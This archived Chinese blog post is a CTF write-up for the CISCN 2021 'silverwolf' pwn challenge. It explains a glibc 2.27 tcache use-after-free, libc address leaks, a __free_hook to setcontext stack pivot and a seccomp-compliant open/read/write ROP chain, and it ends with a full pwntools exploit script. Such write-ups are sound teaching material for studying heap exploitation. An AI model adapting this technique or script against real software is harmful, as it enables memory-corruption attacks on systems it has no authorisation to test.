---
title: PWN学习笔记vol.1 —— Tcache、setcontext和CISCN 2021初赛的silverwolf
author: Tover. L
blog_name: Tover's Blog
blog_url: https://tover.xyz/
source_url: https://tover.xyz/p/PWN-Note-1-Tcache-and-Setcontext
published_at: '2025-02-08'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- writeup
- PWN
summary: 怎么用Tcachebin的UAF到Unsortedbin泄露libc地址，然后用setcontext从free_hook到rop.
license: 版权归原作者所有
content_hash: sha256:348e9c436881244fedaa6596c6f0c1c0f0055cb1f7c984f5b8347f91db75a886
---

> **原文标题**：PWN学习笔记vol.1 —— Tcache、setcontext和CISCN 2021初赛的silverwolf
> **作者 / 博客**：Tover. L（[Tover's Blog](https://tover.xyz/)）
> **原文链接**：<https://tover.xyz/p/PWN-Note-1-Tcache-and-Setcontext>
> **发布日期**：2025-02-08 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

这篇说一下怎么用Tcachebin的UAF到`unsortedbin`泄露`libc`地址，然后用`setcontext`从`free_hook`到`rop`

也是从一道题目说起：[CISCN 2021 初赛]的silverwolf（<https://www.nssctf.cn/problem/912>）

# 找漏洞点

直接看`delete`函数，在`free`后指针没有设`0`，有`UAF`漏洞

![](./images/01.webp)

另外在`libc-2.27`的`tcachebin`基址中，只有一个堆块也可以直接构造`double free`，但是比`UAF`复杂一点，所以这里我就直接用`UAF`（有空再补坑，有兴趣的可以试试）

于是这里基本的攻击思路就和[笔记vol.0](https://tover.xyz/p/PWN-Note_0-Reborn-and-ez-uaf/)的差不多，就是通过`show`泄露地址，通过`edit`构造任意写，然后写到`free_hook`或者`malloc_hook`

接下来细说

# Part.1 泄露heap_base

`heap_base`的泄露方法和[笔记vol.0](https://tover.xyz/p/PWN-Note_0-Reborn-and-ez-uaf/)里的是一样的

就是先`allocate`一个堆块，然后`delete`掉，这样这个堆块的`next`指针就会指向下一个堆块，用`show`就可以泄露`bin`中这个堆块的下一个堆块的地址

正常来说应该是没有下一个堆块的，所以下一个堆块的地址是`0`，但这里程序到用户操作的时候在`bin`中已经有很多的堆块了（盲猜是做`seccomp_rule_add`的时候留下的）

![](./images/02.webp)

所以选一个`tcachebin`中有堆块的大小进行`allocate`就好，比如我用`0x68`，就会分配到`0x70`的`tcachebin`中

PS：其实不用`delete`也行，因为`allocate`的时候会直接取`tcachebin`的堆块，这样的话取`tcachebin`中有至少两个堆块的大小进行`allocate`就好

# Part.2 泄露libc_base

在[笔记vol.0](https://tover.xyz/p/PWN-Note_0-Reborn-and-ez-uaf/)说过，通过把堆块`free`到`unsortedbin`中，可以泄露`main_arena`的地址，然后泄露`libc_base`

但是把堆块放到`unsortedbin`中需要这个堆块满足一些大小的条件，拿个图复习一下（64位的）

![](./images/03.webp)

大概意思就是，如果堆块大小小于`0x420`，而且对应大小的`tcachebin`还有位置（里面有小于`7`个堆块）的话，这个堆块被`free`后就会放到`tcachebin`中

如果对应大小的`tcachebin`被填满了（里面已经有`7`个堆块），而且这个堆块的大小小于等于`128`字节（`0x80`）的话，就会被放到`fastbin`中

如果上面两个条件都不符合，就会被放到`unsortedbin`中，后面看情况再放到`smallbins`或`largebins`中

但在这个题目中，`allocate`分配的大小为`0x78`，就是即使`tcachebin`被填满，还是被放到`fastbin`中，到不了`unsortedbin`

另外，题目的`Index`只能是`0`，就是只有一个指向所分配堆块的指针（下面不妨令这个指针为`chunk`），也就不能直接用分配`7`次的方法填满`tcachebin`

## 方法.1 构造假的chunk

我自己首先想到的方法是，在堆上构造一个`0x420`或以上的堆块，然后利用`UAF`让`chunk`指向这个伪造的堆块，最后进行`delete`把这个堆块`free`掉，就可以到`unsortedbin`中，具体做法是：

首先在Part.1中已经`allocate`并`delete`了一个`0x70`的堆块（不妨记为`chunk(0x70)`），所以可以接着对这个堆块进行`edit`实现`UAF`，这里我就把`UAF`和`fake_chunk`的构造一起做了，写上（比如我写一个`0x420`的`fake_chunk`）

```
chunk(0x70) + 0x00:	| 0                  | 0x70  |
chunk(0x70) + 0x10:	| chunk(0x70) + 0x30 | *     |	<= chunk point at here
chunk(0x70) + 0x20:	| 0                  | 0x420 |  <= my fake_chunk
chunk(0x70) + 0x30:	| *                  | *     |  <= I want chunk point at here
```

由于堆块`chunk(0x70)`已经被`delete`，所以`UAF`后它在`tcachebin`中长这样：

```
-> chunk(0x70) -> chunk(0x70) + 0x30 -> 0
```

所以进行两次`0x68`的`allocate`，`chunk`指针就会指向`chunk(0x70) + 0x30`，就是我构造的`fake_chunk`

又由于分配`tcachebin`的堆块时并不会修改堆块的头部，所以`fake_chunk`的结构依然是完整的

![](./images/04.webp)

于是理论上我再进行一次`delete`就可以对`chunk`指向的`fake_chunk`进行`free`，把它扔进`unsortedbin`中

但实际上并不是，如无意外`delete`后会报错`stopped with exit code -31 (SIGSYS)`

进行调试后发现，对`fake_chunk`进行`free`会触发`glibc-2.27/malloc/malloc.c:4280`的条件（我看的源码是[这个](https://ftp.gnu.org/gnu/libc/glibc-2.27.tar.gz)）

![](./images/05.webp)

然后在`malloc_printerr`的时候会调用一个调用号为`0x14`的`syscall`，不满足`seccomp`沙箱的规则，所以报`SIGSYS`，关于沙箱的部分后面再细说

![](./images/06.webp)

先来看看`malloc.c:4280`的条件是什么意思，根据注释可以知道这里是在检查`fake_chunk`是不是一个正在使用的堆块，具体的做法是，检查物理地址中`fake_chunk`的下一个堆块的`PREV_INUSE`位是否为`1`，如果不是则丢出错误

关于`PREV_INUSE`具体可以参考[CTF wiki](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/heap-structure/#malloc_chunk)，或者翻`malloc.c`源码的话也可以知道，除了拿`tcachebin`和`fastbin`的堆块外，`malloc`成功后都会使用`set_inuse_bit_at_offset(p, s)`标记堆块是否在使用，其中`p`是这个堆块的地址，`s`是堆块的大小，而这个宏的意思就是设置`p + s`（即物理地址的下一个堆块）的`size`中打上`PREV_INUSE`位

![](./images/07.webp)

回到题目中，不妨看一下`nextchunk`长什么样

![](./images/08.webp)

这里可以看到`nextchunk->mchunk_size = 0`，那显然`prev_inuse(nextchunk)`也是`0`，就过不了`check`

继续看下去，下一行的`...7a0`就是一个正常的堆块，而且`PREV_INUSE`位为`1`，所以不妨把原来`fake_chunk`的大小`0x421`改成`0x431`，就可以过`check`了

![](./images/09.webp)

`delete`完成后，`chunk->fd`和`chunk->bk`都指向`main_arena`的某个位置，于是做一次`show`就可以泄露`libc_base`

PS：看回上图，在`...7b0`那一行也是满足`PREV_INUSE`位，那么能不能用`0x441`呢，答案是，这样虽然能过`malloc.c:4280`的`check`，但过不了`malloc.c:4284`的`check`

![](./images/10.webp)

其中`SIZE_SZ`就是一个`word`的大小，64为即`SIZE_SZ = 8`，即一个正常的堆块至少要大于`2`个`word`

![](./images/11.webp)

另外这个堆块的大小也不能超过`av->system_mem`（`av`指向`main_arena`），即已经分配的堆的大小，`vmmap`中的`[heap]`，所以即使用`0x451`也不行

所以好像还是把`nextchunk`构造到正常的堆块简单一点

## 方法.2 利用tcache_perthread_struct

在NSS上还看到了@Decline的[另一种解法](https://www.nssctf.cn/note/set/4511)（反正他写得最长，就@他了），就是通过改`tcache_perthread_struct`然后把`tcache_perthread_struct`给`free`掉

先看看这个`tcache_perthread_struct`是啥，在代码中的定义是（其中如果没对源码进行修改的话，`TCACHE_MAX_BINS = 64`）

![](./images/12.webp)

这里的`counts`记录的是从`0x20`到`0x410`这`64`个`tcachebin`中塞了多少个堆块，按注释的说法存这个是为了加速计算，`entries`就是这`64`个`tcachebin`的链表头

在调用`malloc`（或其他作用类似的函数）时，都会调用一个叫`MAYBE_INIT_TCACHE ()`的宏，这个宏中检查`tchcha`是否已经被初始化，如果没有的话会调用一个叫`tcache_init`的函数，这个函数会新建一个`tcache_perthread_struct`结构，然后把这个结构分配到堆上

```c
static void
tcache_init(void)
{
  mstate ar_ptr;
  void *victim = 0;
  const size_t bytes = sizeof (tcache_perthread_struct);

  if (tcache_shutting_down)
    return;

  arena_get (ar_ptr, bytes);
  victim = _int_malloc (ar_ptr, bytes);
  if (!victim && ar_ptr != NULL)
    {
      ar_ptr = arena_get_retry (ar_ptr, bytes);
      victim = _int_malloc (ar_ptr, bytes);
    }

  if (ar_ptr != NULL)
    __libc_lock_unlock (ar_ptr->mutex);

  /* In a low memory situation, we may not be able to allocate memory
     - in which case, we just keep trying later.  However, we
     typically do this very early, so either there is sufficient
     memory, or there isn't enough memory to do non-trivial
     allocations anyway.  */
  if (victim)
    {
      tcache = (tcache_perthread_struct *) victim;
      memset (tcache, 0, sizeof (tcache_perthread_struct));
    }

}
```

用人话来说，就是在正常情况下，这个`tcache_perthread_struct`结构会是堆中的第一个堆块，也就是在`heap_base`的位置，大概长这样：

![](./images/13.webp)

这个堆块的大小是`0x250`，所以把这个堆块`free`的话不会落到`fastbin`中，但它依然会落到`tcachebin`中

所以@Decline的做法是修改`tcache_perthread_struct`中大小为`0x250`的`tcachebin`的`counts`为`7`，这个`7`即`tcachebin`的最大容量，这样操作后就可以一键把大小为`0x250`的`tcachebin`填满

然后再对`tcache_perthread_struct`进行`delete`时，就不会放到`tcache`，而因为`0x250`大于`fastbin`的大小，所以就会放到`unsortedbin`中

接下来再看`nextchunk`也是一个正常的堆块，所以就可以正常地把`tcache_perthread_struct`给`free`到`unsortedbin`中

最后就是老套路，用`show`泄露`libc_base`

这个做法还能修改`entries`，让`tcachebin`的链头直接指向想要读写的地方，非常地方便，不过缺点是可能会把`tcache`改坏

具体可以去看@Decline的exp

# Part.3 用setcontext劫持控制流

按照[笔记vol.0](https://tover.xyz/p/PWN-Note_0-Reborn-and-ez-uaf/)的做法，到这里直接往`free_hook`写`one_gadget`就行了，但实际上并不是

看一下程序在初始化的时候还运行了`seccomp`沙箱

![](./images/14.webp)

大概意思是只能使用调用号`0`、`1`和`2`进行`syscall`，也就是`open`、`read`和`write`

如果使用`one_gadget`的话，就会调用`execve`，违反了`seccomp`沙箱的规则，会`SIGSYS`

于是接下来的做法应该是要写一段`orw`的`rop`，而正常的程序或者`libc`是不会有这样的`orw`的（而且还是要打开`/flag`），也就不能找到这样的`one_gadget`往`free_hook`上写

所以就需要一种方法，从`free_hook`到`rop`劫持控制流，[网上查了一下](https://www.cnblogs.com/xiaochange/p/18631411)说可以用`setcontext`

`setcontext`的作用是做上下文恢复，它可以把一个`ucontext_t` 结构体的内容恢复到寄存器中，但在这里我们并不关心他的具体功能，翻一下`setcontext + 53`的位置有一段这样的`gadget`（注意，只是`libc-2.27`）

![](./images/15.webp)

其中`rdi`就是指向`ucontext_t` 结构体的指针，这段`gadget`做的就是把`ucontext_t` 结构体的内容恢复到每个寄存器中，包括`rsp`

所以如果可以控制`rdi + 0xa0`的话，就可以控制`rsp`，也就可以把栈迁移到另一个写好`rop`的地方

这里要注意还需要把`rdi + 0xa8`，也就是恢复`rcx`的地方控制成一个`rop`（最好是只有`ret`），不然`setcontext + 94`的`push rcx`和`setcontext + 127`的`ret`可能会使得程序崩溃

那么该如何控制这个`rdi`呢，再来看一下`free_hook`

![](./images/16.webp)

在调用`free`函数时，内部会先检查`free_hook`上是否有东西（是不是`NULL`），如果有的话就调用`free_hook`上的地址

其中传进去的第一个参数（`rdi`）是所`free`的堆块的地址，第二个参数（`rsi`）好像是`free`完后的返回地址

也就是只要往`free_hook`上写上`setcontext + 53`，再往一个堆块上写上`ucontext_t` 结构体，然后把这个堆块`free`掉，就可以把栈移到任意位置

但是还有一个问题是，这样的话至少需要写到`rdi + 0xa8`，而题目中的`allocate`最大只能`0x78`，所以至少需要`allocate`到两个连续的堆块才行

注意`tcachebins`和`fastbins`上本来是有东西的，所以这时每次进行`allocate`的位置其实挺乱的，当然你可以找到`tcachebins`的规律来`allocate`两个连续的堆块，但我想到的另一个方法是可以先进行多次`allocate`清空掉`tcachebins`和`fastbins`，然后把两个连续的堆块分配到`top_chunk`的上两个堆块

具体做法是：

首先选择最大的两种堆块`0x80`和`0x70`，清空掉这两种堆块的`tcachebins`和`fastbins`，我测试的话进行`7`次`0x78`的`allocate`和`13`次`0x68`的`allocate`就可以清空

这时如果再申请`0x80`或`0x70`的堆块就不会从已分配过的地方拿堆块，而是从`top_chunk`中

至于为什么要选两种大小，是因为我最后想要叠出来的两个堆块大概长成

```
old_chunks
chunk1		<= rdi
chunk2
top_chunk
```

用人话来说就是我需要`chunk`指向靠上面（低地址）的那个堆块，如果只用一种大小的话，无论怎么弄`chunk`都只能指向靠下面（高地址）的堆块，所以就要弄两种大小，结合`delete`操作来叠堆块

然后就要思考叠堆块的策略，我的做法是，先申请一个`0x70`的堆块，然后`delete`掉，这是堆上长的是

```
old_chunks
chunk0(0x70)		<= deleted
top_chunk
```

然后再去申请两个`0x80`的堆块，就是

```
old_chunks
chunk0(0x70)		<= deleted
chunk1(0x80)
chunk2(0x80)		<= chunk
top_chunk
```

这时再申请一个`0x70`的堆块，就可以拿回`chunk0`

```
old_chunks
chunk0(0x70)		<= chunk(rdi)
chunk1(0x80)
chunk2(0x80)
top_chunk
```

这样就可以往`chunk0`和`chunk1`上写`ucontext_t` 结构体，顺便还能在`chunk2`上写之后的`rop`

![](./images/17.webp)

最后按照上面的方法写`free_hook`和`ucontext_t` 结构体就好了

# Part.4 构造ORW

最后来看看该怎么写`orw`的`rop`，也就是`open -> read -> write`

稍微复习一下，虽然这三个都是系统调用，但在`libc`中有对应的函数去调用，看了一下，传参其实和系统调用的一样，其中`read`和`write`在`unistd.h`，`open`在`fcntl.h`

```c
/* oflags */
#define O_RDONLY	     00		// read only
#define O_WRONLY	     01		// write only
#define O_RDWR		     02		// read and write

/* Open FILE and return a new file descriptor for it, or -1 on error.
   OFLAG determines the type of access used.  If O_CREAT or O_TMPFILE is set
   in OFLAG, the third argument is taken as a `mode_t', the mode of the
   created file.

   This function is a cancellation point and therefore not marked with
   __THROW.  */
extern int open (const char *__file, int __oflag, ...) __nonnull ((1));

/* Read NBYTES into BUF from FD.  Return the
   number read, -1 for errors or 0 for EOF.

   This function is a cancellation point and therefore not marked with
   __THROW.  */
extern ssize_t read (int __fd, void *__buf, size_t __nbytes) __wur;

/* Write N bytes of BUF to FD.  Return the number written, or -1.

   This function is a cancellation point and therefore not marked with
   __THROW.  */
extern ssize_t write (int __fd, const void *__buf, size_t __n) __wur;
```

现在需要做的是，先用`open`打开`/flag`文件拿到一个`fd`，然后用`read`读`fd`的内容到`heap`上的`buffer`中，最后用`write`把`buffer`的内容写到`stdout`，打印到屏幕中，其中`64`位`linux`中：

- `stdin`的`fd`是`0`，`stdout`的`fd`是`1`，`stderr`的`fd`是`2`
- `read`的系统调用号是`0`，`write`的系统调用号是`1`，`open`的系统调用号是`2`，
- 做系统调用可以调用`syscall`这个`rop`，系统调用号放在`rax`，传参按照`rdi -> rsi -> rdx -> r10 -> r8 -> r9`的顺序

于是可以写出以下的rop

```
pop rax, 2		; open
pop rdi, file   ; file points at "/flag\x00"
pop rsi, 0		; oflags = O_RDONLY
syscall			; call open("/falg", O_RDONLY), return fd=3

pop rax, 0		; read
pop rdi, 3,     ; fd of /flag
pop rsi, buffer	; buffer
pop rdx, n		; read n bytes
syscall			; call read(3, buffer, n)

pop rax, 0		; write
pop rdi, 1		; fd = stdout
pop rsi, buffer	; buffer
pop rdx, n		; write n bytes
syscall			; call write(stdout, buffer, n)
```

但这样的话就需要`(7 + 9 + 9) * 8 = 0xc8`字节的`rop`，而我上面申请写`rop`的堆块只有`0x78`大小，如果再申请一块的话就太麻烦了，所以需要想办法压缩`rop`的数量

1. 可以直接调用`libc`中的`open`、`read`和`write`函数，这样就少了用`pop rax`设置系统调用号的几个`rop`
2. 在`setcontext`恢复上下文的时候，可以先把`rsi`设成`0`和把`rdx`设成`n`，由于我这里的构造问题，不能搞`rdi + 0x68`，所以不能设`rdi`（果然还是需要优化一下的，比如上面把`0x70`和`0x80`的分配顺序反过来）
3. 在调用完`read`后，调用`write`时其实`buffer`和`n`都不需要变，于是在调用`write`的时候只要改`fd`就好

于是`rop`就可以改成

```
pop rdi, file   ; file points at "/flag\x00"
libc_open		; call open("/falg", O_RDONLY), return fd=3

pop rdi, 3,     ; fd of /flag
pop rsi, buffer	; buffer
linc_read		; call read(3, buffer, n)

pop rdi, 1		; fd = stdout
linc_write		; call write(stdout, buffer, n)
```

这样就只需要`(3 + 5 + 3) * 8 = 0x58`字节的`rop`，满足大小

但实际操作的时候，在调`open`的时候会报`SIGSYS`，调了一下，发现其实调用`open`的时候，里面调的其实是`openat`，而`openat`的调用号是`0x101`，所以沙箱就爆了

![](./images/18.webp)

而`read`和`write`都没这个问题

![](./images/19.webp)

![](./images/20.webp)

所以最后把`open`改回用`syscall`调就好

```
pop rax, 2		; open
pop rdi, file   ; file points at "/flag\x00"
syscall			; call open("/falg", O_RDONLY), return fd=3

pop rdi, 3,     ; fd of /flag
pop rsi, buffer	; buffer
linc_read		; call read(3, buffer, n)

pop rdi, 1		; fd = stdout
linc_write		; call write(stdout, buffer, n)
```

需要`(5 + 5 + 3) * 8 = 0x68`字节，也满足

# 参考Exp

上面都说完了，最后给个参考代码

```python
from pwn import *
from time import sleep
context.log_level = 'debug'
context.terminal = ['wt.exe', 'bash', '-c']
T = 0.1

LOCAL = False
AUTOGDB = True
if LOCAL:
    env = {'LD_LIBRARY_PATH': '.'}
    r = process('./silverwolf', env=env)
    if AUTOGDB:
        gid, g = gdb.attach(r, api=True, gdbscript='')
        sleep(1)
        AUTOGDB and g.execute('dir /home/tover/SHARE/Lab/gnu_libc/glibc-2.27.tar/glibc-2.27/malloc/') and sleep(T)
        AUTOGDB and g.execute('c') and sleep(T)
    else:
        gdb.attach(r, gdbscript='dir /home/tover/SHARE/Lab/gnu_libc/glibc-2.27.tar/glibc-2.27/malloc/')
        input('Waiting GDB...')
else:
    AUTOGDB = False
    r = remote('node4.anna.nssctf.cn', 28103)

def allocate(size):
    r.sendlineafter(b'choice:', b'1')
    r.sendlineafter(b'Index:', b'0')
    r.sendlineafter(b'Size:', str(size).encode())
    sleep(T)

def edit(content):
    r.sendlineafter(b'choice:', b'2')
    r.sendlineafter(b'Index:', b'0')
    r.sendlineafter(b'Content:', content)
    sleep(T)

def show():
    r.sendlineafter(b'choice:', b'3')
    r.sendlineafter(b'Index:', b'0')
    r.recvuntil(b'Content: ')
    return r.recvline()[:-1]

def delete():
    r.sendlineafter(b'choice:', b'4')
    r.sendlineafter(b'Index:', b'0')
    sleep(T)

allocate(0x68)
delete()
AUTOGDB and g.execute('p "leak heap_base"') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)
AUTOGDB and g.execute('hexdump *(size_t*)$rebase(0x202058)-0x10 128') and sleep(T)
heap_base = u64(show().ljust(8, b'\x00')) - 0x10d0
print(f'{hex(heap_base) = }')

AUTOGDB and g.execute('p "leak libc_base"') and sleep(T)
fake_chunk = p64(0) + p64(0x431) + p64(0) + p64(0)  # 0x431 -> prev_inuse(nextchunk) == 1 (in malloc.c:4280)
edit(p64(heap_base + 0x1380) + p64(0) + fake_chunk)
allocate(0x68)
allocate(0x68)
AUTOGDB and g.execute('x/gx $rebase(0x202058)') and sleep(T)
AUTOGDB and g.execute(f'hexdump {heap_base + 0x1350} 128') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)
AUTOGDB and g.execute(f'hexdump {heap_base + 0x1370 + 0x430} 128') and sleep(T) # make sure this is a chunk

#AUTOGDB and g.execute('b free') and sleep(T)
delete()
#libc_base = u64(show().ljust(8, b'\x00')) - 0x39fc80    # debug
libc_base = u64(show().ljust(8, b'\x00')) - 0x3ebca0
print(f'{hex(libc_base) = }')

AUTOGDB and g.execute('p "write free_hook"') and sleep(T)
# clean bins before write free_hook
for _ in range(13):
    allocate(0x68)
for _ in range(7):
    allocate(0x78)
allocate(0x68)
delete()
AUTOGDB and g.execute('bins') and sleep(T)

#libc = ELF('libc-2.27-debug.so') # debug
libc = ELF('libc-2.27.so')
libc_free_hook = libc_base + libc.symbols['__free_hook']
libc_setcontext = libc_base + libc.symbols['setcontext']

allocate(0x38)
delete()
edit(p64(libc_free_hook))
AUTOGDB and g.execute('bins') and sleep(T)
allocate(0x38)
allocate(0x38)

'''
=> 0x7f2eacaae1b5 <setcontext+53>:      mov    rsp,QWORD PTR [rdi+0xa0]
   0x7f2eacaae1bc <setcontext+60>:      mov    rbx,QWORD PTR [rdi+0x80]
   0x7f2eacaae1c3 <setcontext+67>:      mov    rbp,QWORD PTR [rdi+0x78]
   0x7f2eacaae1c7 <setcontext+71>:      mov    r12,QWORD PTR [rdi+0x48]
   0x7f2eacaae1cb <setcontext+75>:      mov    r13,QWORD PTR [rdi+0x50]
   0x7f2eacaae1cf <setcontext+79>:      mov    r14,QWORD PTR [rdi+0x58]
   0x7f2eacaae1d3 <setcontext+83>:      mov    r15,QWORD PTR [rdi+0x60]
   0x7f2eacaae1d7 <setcontext+87>:      mov    rcx,QWORD PTR [rdi+0xa8]
   0x7f2eacaae1de <setcontext+94>:      push   rcx
   0x7f2eacaae1df <setcontext+95>:      mov    rsi,QWORD PTR [rdi+0x70]
   0x7f2eacaae1e3 <setcontext+99>:      mov    rdx,QWORD PTR [rdi+0x88]
   0x7f2eacaae1ea <setcontext+106>:     mov    rcx,QWORD PTR [rdi+0x98]
   0x7f2eacaae1f1 <setcontext+113>:     mov    r8,QWORD PTR [rdi+0x28]
   0x7f2eacaae1f5 <setcontext+117>:     mov    r9,QWORD PTR [rdi+0x30]
   0x7f2eacaae1f9 <setcontext+121>:     mov    rdi,QWORD PTR [rdi+0x68]     <= can not use...
   0x7f2eacaae1fd <setcontext+125>:     xor    eax,eax
   0x7f2eacaae1ff <setcontext+127>:     ret
'''
edit(p64(libc_setcontext + 53))
AUTOGDB and g.execute('x/gx $rebase(0x202058)') and sleep(T)
AUTOGDB and g.execute('hexdump *(size_t*)$rebase(0x202058)-0x10 128') and sleep(T)
AUTOGDB and g.execute(f'x/gx {libc_free_hook}') and sleep(T)

# construct setcontext structure
libc_ret = libc_base + 0x8aa
sc = [0 for _ in range(22)]
sc[0xa8//8] = libc_ret
sc[0xa0//8] = heap_base + 0x1a10
sc[0x88//8] = 1997    # count
sc = b''.join([p64(_) for _ in sc])
sc += b'/flag\x00\x00\x00'      # heap_base + 0x19d0

# construct rop of orw
libc_pop_rdi = libc_base + 0x215bf
libc_pop_rsi = libc_base + 0x23eea
libc_pop_rdx = libc_base + 0x1b96
libc_pop_rax = libc_base + 0x43ae8
libc_syscall = libc_base + 0xd2745
libc_open = libc_base + libc.symbols['open']
libc_read = libc_base + libc.symbols['read']
libc_write = libc_base + libc.symbols['write']
rop = [
    libc_pop_rax, 2,                    # open
    libc_pop_rdi, heap_base + 0x19d0,   # file
    #libc_pop_rsi, 0,                   # oflags
    libc_syscall,
    libc_pop_rdi, 3,                    # fd
    libc_pop_rsi, heap_base + 0x2000,   # buf
    #libc_pop_rdx, 1997,                # count
    libc_read,
    libc_pop_rdi, 1,                    # fd: stdout
    #libc_pop_rsi, heap_base + 0x2000,  # buf
    #libc_pop_rdx, 1997,                # count
    libc_write
]
assert len(rop) < 0x78 // 8
rop = b''.join([p64(_) for _ in rop])

'''
+0000 0x55ec22c7f910  00 00 00 00 00 00 00 00  71 00 00 00 00 00 00 00  │........│q.......│
+0010 0x55ec22c7f920  30 30 30 30 30 30 30 30  30 30 30 30 30 30 30 30  │00000000│00000000│     <= rdi
... ↓            skipped 4 identical lines (64 bytes)
+0060 0x55ec22c7f970  30 30 30 30 30 30 30 30  30 30 30 30 30 30 30 30  │00000000│00000000│
+0070 0x55ec22c7f980  30 30 30 30 30 30 30 30  81 00 00 00 00 00 00 00  │00000000│........│
+0080 0x55ec22c7f990  31 31 31 31 31 31 31 31  31 31 31 31 31 31 31 31  │11111111│11111111│     <= rdi + 0x70
... ↓            skipped 5 identical lines (80 bytes)
+00e0 0x55ec22c7f9f0  31 31 31 31 31 31 31 31  31 31 31 31 31 31 31 31  │11111111│11111111│
+00f0 0x55ec22c7fa00  31 31 31 31 31 31 31 31  81 00 00 00 00 00 00 00  │11111111│........│
+0100 0x55ec22c7fa10  32 32 32 32 32 32 32 32  32 32 32 32 32 32 32 32  │22222222│22222222│
... ↓            skipped 5 identical lines (80 bytes)
+0160 0x55ec22c7fa70  32 32 32 32 32 32 32 32  32 32 32 32 32 32 32 32  │22222222│22222222│
+0170 0x55ec22c7fa80  32 32 32 32 32 32 32 32  81 f5 01 00 00 00 00 00  │22222222│........│
+0180 0x55ec22c7fa90  00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  │........│........│
... ↓            skipped 6 identical lines (96 bytes)
+01f0 0x55ec22c7fb00  00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  │........│........│
'''
# construct chunk(0x68) before chunk(0x78)
allocate(0x78)
edit(sc[0x70:])
allocate(0x78)  # heap_base + 0x1a10
edit(rop)
allocate(0x68)
edit(sc[:0x68])
AUTOGDB and g.execute('hexdump *(size_t*)$rebase(0x202058)-0x10 256') and sleep(T)

AUTOGDB and g.execute('p "call libc_setcontext + 53"') and sleep(T)
AUTOGDB and g.execute(f'hexdump {hex(heap_base + 0x1a10)} 128') and sleep(T)
#AUTOGDB and g.execute(f'b *{hex(libc_setcontext + 53)}') and sleep(T)
#AUTOGDB and g.execute(f'b *{hex(libc_read)}') and sleep(T)
AUTOGDB and g.execute(f'b *{hex(libc_setcontext + 127)}') and sleep(T)
delete()

r.interactive()
r.close()
```

# 历史笔记

- [PWN学习笔记vol.0 —— 复健与HNCTF 2022 WEEK4的ez_uaf](https://tover.xyz/p/PWN-Note_0-Reborn-and-ez-uaf/)
